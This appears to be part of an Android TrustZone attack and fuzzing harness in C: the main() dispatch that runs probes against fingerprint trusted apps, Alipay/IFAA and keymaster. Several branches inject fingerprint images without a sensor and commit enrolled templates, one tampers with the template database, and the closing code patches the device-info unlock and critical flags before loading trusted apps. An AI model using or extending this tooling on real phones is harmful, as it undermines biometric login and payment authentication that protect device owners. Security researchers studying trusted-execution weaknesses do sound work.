    /* Alipay/IFAA parser response dump. */
    if (g_ifaa_resp) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-resp uid=%d pid=%d\n", getuid(), getpid());
        ifaa_resp_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA crash classifier. */
    if (g_ifaa_crash) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-crash uid=%d pid=%d\n", getuid(), getpid());
        ifaa_crash_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA structured payload probe. */
    if (g_ifaa_tlv) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-tlv uid=%d pid=%d\n", getuid(), getpid());
        ifaa_tlv_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA oracle-guided payload fuzz. */
    if (g_ifaa_fuzz) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-fuzz uid=%d pid=%d\n", getuid(), getpid());
        ifaa_fuzz_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA first contact (safe branches only). */
    if (g_ifaa) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa uid=%d pid=%d\n", getuid(), getpid());
        ifaa_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Keymaster vendor command probe (non-destructive first pass). */
    if (g_km_probe) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== km-probe uid=%d pid=%d\n", getuid(), getpid());
        km_probe_cmds(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* TA reachability inventory (no commands). */
    if (g_ta_enum) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ta-enum uid=%d pid=%d\n", getuid(), getpid());
        ta_enum_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* fpctzapp fs group live test (store/load/tamper). */
    if (g_fpc_fsdb) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-fsdb uid=%d pid=%d\n", getuid(), getpid());
        fpc_fsdb_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* fpctzapp seeded identify fuzz (real captured raster seed). */
    if (g_fpc_seedimg) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-seedimg uid=%d pid=%d\n", getuid(), getpid());
        fpc_seedimg_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* fpctzapp declared-length trust probe. */
    if (g_fpc_oversize) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-oversize uid=%d pid=%d\n", getuid(), getpid());
        fpc_oversize_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* fpctzapp identify fuzz against the enrolled template. */
    if (g_fpc_identify) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-identify uid=%d pid=%d\n", getuid(), getpid());
        fpc_identify_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Copy device TA images for host comparison (root window). */
    if (g_cpfw) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== cpfw uid=%d pid=%d\n", getuid(), getpid());
        cpfw_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* fpctzapp image-parser fuzz. */
    if (g_fpc_fuzzimg) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-fuzzimg uid=%d pid=%d\n", getuid(), getpid());
        fpc_fuzzimg_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* goodixfp cmd1 INIT + cmd51 state test. */
    if (g_gx4) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== gx4 uid=%d pid=%d\n", getuid(), getpid());
        gx4_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* goodixfp cmd51 structured token tests. */
    if (g_gx3) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== gx3 uid=%d pid=%d\n", getuid(), getpid());
        gx3_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* goodixfp isolated cmd39/cmd51 + liveness test. */
    if (g_gx2) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== gx2 uid=%d pid=%d\n", getuid(), getpid());
        gx2_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* goodixfp length-gap campaign (short requests + cmd39 index). */
    if (g_gx_fuzz) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== gx-fuzz uid=%d pid=%d\n", getuid(), getpid());
        gx_fuzz_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* goodixfp safe probe session. */
    if (g_gx) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== gx uid=%d pid=%d\n", getuid(), getpid());
        gx_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Full enrolment + end_enrol (commits the wrapped template DB). */
    if (g_fpc_end) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-end uid=%d pid=%d\n", getuid(), getpid());
        fpc_end_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Multi-touch enrolment: repeated inject/enrol, RAM-only. */
    if (g_fpc_mt) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-multitouch uid=%d pid=%d\n", getuid(), getpid());
        fpc_multitouch_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Enrolment variants: each raster in a fresh TA session. */
    if (g_fpc_var) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-enrol-var uid=%d pid=%d\n", getuid(), getpid());
        fpc_enrol_var_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Sensor-free enrolment step: begin_enrol -> inject -> enrol,
       RAM-only (no end_enrol, no DB write). */
    if (g_fpc_enrol) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-enrol uid=%d pid=%d\n", getuid(), getpid());
        fpc_enrol_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Sensor-free fpctzapp image injection: (6,4) inject a 0x2a00-byte
       raster, retrieve it, qualify it. */
    if (g_fpc_inject) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-inject uid=%d pid=%d\n", getuid(), getpid());
        fpc_inject_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Dedicated safe fpctzapp session: run only the fpc probes (gated by
       /data/local/tmp/hfpc_on) and exit; no keymaster fuzz phases. */
    if (g_fpc) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc uid=%d pid=%d\n", getuid(), getpid());
        fpc_real_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    void *dev = mmap(NULL, DEV_SIZE, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (dev == MAP_FAILED) { perror("mmap"); return 1; }
    memset(dev, 0, DEV_SIZE);
    if (devblock) load_dev_block(devblock, dev);
    else if (devfile) load_dev_file(devfile, dev);
    else load_dev_block(DEFAULT_DEV, dev);

    uint32_t *u = (uint32_t *)dev;
    fprintf(stderr, "[*] devinfo: +00=%08x +04=%08x +08=%08x +0c=%08x +10=%08x +14=%08x +18=%08x\n",
            u[0], u[1], u[2], u[3], u[4], u[5], u[6]);
    *(uint32_t *)((uint8_t *)dev + UNLOCK_OFF) = 1;
    if (critical) *(uint32_t *)((uint8_t *)dev + CRIT_OFF) = 1;
    fprintf(stderr, "[*] devinfo patched: +10=%08x +18=%08x\n", u[4], u[6]);
    if (g_dev2_path) {
        g_dev2buf = calloc(1, DEV_SIZE);
        if (g_dev2buf && load_dev_file(g_dev2_path, g_dev2buf) == 0) {
            *(uint32_t *)(g_dev2buf + UNLOCK_OFF) = 1;
            fprintf(stderr, "[*] dev2 loaded patched +10=1\n");
        }
        fflush(NULL); fsync(2);
    }

    if (g_probe) {
        probe_sweep();
        dump_diag();
        return 0;
    }
    if (g_fuzz) {
        fuzz_mode();
        dump_diag();
        return 0;
    }
    if (g_seq) {
        char *dup = strdup(g_seq), *save = NULL;
        int any = 0;
        for (char *tok = strtok_r(dup, ",", &save); tok; tok = strtok_r(NULL, ",", &save)) {
            g_seq_unload = 0;
            size_t tl = strlen(tok);
            if (tl && tok[tl - 1] == '+') { tok[tl - 1] = 0; g_seq_unload = 1; }
            fprintf(stderr, "[*] seq load app=%s path=%s unload=%d\n", tok, g_path,
                    g_seq_unload);
            fflush(NULL); fsync(2);
            run_mode(dev, tok, cmd, start_size, inline_layout, mode, critical);
            any = 1;
            usleep(200000);
        }
        free(dup);
        fprintf(stderr, "[*] client seq done any=%d\n", any);
        fflush(NULL); fsync(2);
        dump_diag();
        return any ? 0 : 2;
    }
    if (all_modes) {
        static const char *modes[][2] = {
            {"off:0", "inline"}, {"phys", "header"}, {"user", "header"},
            {"zero", "header"}, {"off:12", "inline"},
        };
        for (int i = 0; i < 5; i++) {
            int il = !strcmp(modes[i][1], "inline");
            run_mode(dev, name, cmd, start_size, il, modes[i][0], critical);
            usleep(100000);
        }
        return 0;
    }
    return run_mode(dev, name, cmd, start_size, inline_layout, mode, critical) < 0;
}
